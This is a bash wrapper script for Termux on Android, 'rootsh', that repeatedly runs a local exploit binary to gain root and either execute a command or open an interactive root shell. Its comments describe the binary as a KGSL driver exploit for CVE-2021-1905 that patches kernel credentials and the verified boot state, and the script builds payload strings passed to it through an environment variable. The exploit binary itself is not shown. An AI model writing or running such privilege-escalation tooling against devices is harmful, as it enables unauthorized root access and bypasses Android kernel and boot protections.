#!/data/data/com.termux/files/usr/bin/bash
# rootsh - run a command, or open an interactive shell, as uid 0.
#
#   rootsh                 # interactive root shell (bash)
#   rootsh bash            # interactive root bash
#   rootsh sh              # interactive root sh
#   rootsh 'id; uname -a'  # run one command as root
#
# Rooted via the KGSL physical-R/W exploit (CVE-2021-1905 deterministic
# PRE-error-path orphan; patches cred + verified_boot_state=1).
#
# Env: ROOTSH_TRIES (default 15), KG_LOG (persistent O_SYNC trace)
#      GB is kept for compatibility but is ignored by the current exploit.
set -u
HOME_DIR=/data/data/com.termux/files/home
PREFIX_DIR=/data/data/com.termux/files/usr
STAGE=/data/local/tmp
RPATH=/system/bin:/system/xbin:/vendor/bin:/sbin:/bin:$PREFIX_DIR/bin
GB="${GB:-160}"; export GB
# Persistent O_SYNC exploit trace (survives panic/reboot; $PREFIX/tmp does not).
KG_LOG="${KG_LOG:-$HOME_DIR/.kgroot-trace.log}"; export KG_LOG

if [ -n "${KG_EXE:-}" ]; then
    EXE="$KG_EXE"
elif [ -x "$HOME_DIR/kgsl-r15p/kgroot" ]; then
    EXE="$HOME_DIR/kgsl-r15p/kgroot"
else
    EXE=/data/data/com.termux/files/usr/tmp/opencode/kgroot
fi
DIR="$(dirname -- "$EXE")"

if [ ! -x "$EXE" ]; then echo "rootsh: missing exploit $EXE" >&2; exit 127; fi
[ -z "${TERM:-}" ] && TERM=xterm
export TERM

is_shell() {
    case "$(basename -- "$1" 2>/dev/null)" in
        bash|sh|mksh|zsh|ash|dash) return 0 ;;
    esac
    return 1
}

MODE=cmd
SHELLBIN=
STAGE_CMD=
if [ "$#" -eq 0 ]; then
    MODE=shell
    if [ -x "$PREFIX_DIR/bin/bash" ]; then SHELLBIN="$PREFIX_DIR/bin/bash"; else SHELLBIN=/system/bin/sh; fi
elif [ "$#" -eq 1 ] && is_shell "$1"; then
    MODE=shell
    case "$1" in
        /*) SHELLBIN="$1" ;;
        *)  if [ -x "$PREFIX_DIR/bin/$1" ]; then SHELLBIN="$PREFIX_DIR/bin/$1"
            else SHELLBIN="$(command -v -- "$1" 2>/dev/null || echo "/system/bin/$1")"; fi ;;
    esac
    [ -x "$SHELLBIN" ] || SHELLBIN=/system/bin/sh
else
    CMD="$*"
fi

if [ "$MODE" = shell ]; then
    # V10.5 sets g_boot_state=1, which bypasses do_execveat_common's /data
    # exec restriction, so Termux shells can be executed in place.  Do NOT
    # copy Termux bash to /data/local/tmp: it is dynamically linked and its
    # $ORIGIN/../lib runpath breaks there (missing libreadline symbols).
    SHELL_RUN="$SHELLBIN"
fi

attempt=0
MAX="${ROOTSH_TRIES:-15}"

while [ "$attempt" -lt "$MAX" ]; do
    attempt=$((attempt+1))
    OUTF="$DIR/.rootsh.out.$$"
    RCF="$DIR/.rootsh.rc.$$"
    SENT="$DIR/.rootsh.sent.$$"
    LOG="$DIR/.rootsh.log.$$"
    rm -f "$OUTF" "$RCF" "$SENT" "$LOG"
    : > "$OUTF" 2>/dev/null; : > "$RCF" 2>/dev/null

    if [ "$MODE" = shell ]; then
        PAYLOAD="umask 022; export PATH=$RPATH; export HOME=$HOME_DIR; export PREFIX=$PREFIX_DIR; export TERM=$TERM; if '$SHELL_RUN' -c : >/dev/null 2>&1; then RUN='$SHELL_RUN'; else RUN=/system/bin/sh; fi; if [ -r /dev/tty ]; then \"\$RUN\" -i </dev/tty >/dev/tty 2>&1; else \"\$RUN\" -i; fi; __rc=\$?; echo \$__rc > '$RCF'; : > '$SENT'"
        echo "rootsh: attempt $attempt/$MAX - opening root shell ($(basename -- "$SHELL_RUN"))..." >&2
        KG_CMD="$PAYLOAD" "$EXE" </dev/null >"$LOG" 2>&1
        if [ -f "$SENT" ]; then rc=$(cat "$RCF" 2>/dev/null); rm -f "$OUTF" "$RCF" "$SENT" "$LOG"; exit "${rc:-0}"; fi
    else
        PAYLOAD="umask 022; export PATH=$RPATH; export HOME=$HOME_DIR; export PREFIX=$PREFIX_DIR; { $CMD ; } >'$OUTF' 2>&1; __rc=\$?; echo \$__rc > '$RCF'; : > '$SENT'"
        echo "rootsh: attempt $attempt/$MAX - running as root..." >&2
        KG_CMD="$PAYLOAD" "$EXE" </dev/null >"$LOG" 2>&1
        if [ -f "$SENT" ]; then
            cat "$OUTF" 2>/dev/null
            rc=$(cat "$RCF" 2>/dev/null); [ -z "$rc" ] && rc=0
            rm -f "$OUTF" "$RCF" "$SENT" "$LOG"
            exit "$rc"
        fi
    fi
    sleep 1
done

echo "rootsh: could not obtain root after $attempt attempts (see $KG_LOG; reboot if a stale worker is stuck)" >&2
rm -f "$OUTF" "$RCF" "$SENT" "$LOG" 2>/dev/null
exit 1
